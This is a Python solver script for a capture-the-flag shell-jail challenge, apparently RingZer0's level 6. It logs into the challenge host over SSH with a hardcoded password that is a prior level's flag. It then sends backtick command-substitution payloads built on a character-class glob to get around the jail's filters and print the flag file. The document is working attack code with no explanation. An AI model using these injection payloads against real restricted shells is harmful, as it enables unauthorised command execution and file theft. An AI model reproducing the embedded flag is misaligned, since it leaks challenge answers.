#!/usr/bin/env python3
import re
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")
GLOB = "[a-z][a-z][a-z][a-z].[a-z][a-z][a-z]"


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.8
        time.sleep(0.05)
    return "".join(chunks)


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="xterm", width=180, height=60)
    transcript = [read_some(chan, 3.0)]
    for payload in [
        f"`uniq {GLOB}`",
        f"login `uniq {GLOB}`",
        f"whoami `uniq {GLOB}`",
        f"join `uniq {GLOB}` A",
    ]:
        chan.sendall(payload + "\n")
        transcript.append(f"\n$ {payload}\n")
        transcript.append(read_some(chan, 4.0))
        if FLAG_RE.search(transcript[-1]):
            break
    chan.close()
    client.close()
    text = "".join(transcript)
    print(text, end="")
    flags = FLAG_RE.findall(text)
    if flags:
        print(f"LEVEL6_FLAG={flags[-1]}")
        return 0
    print("NO_FLAG")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
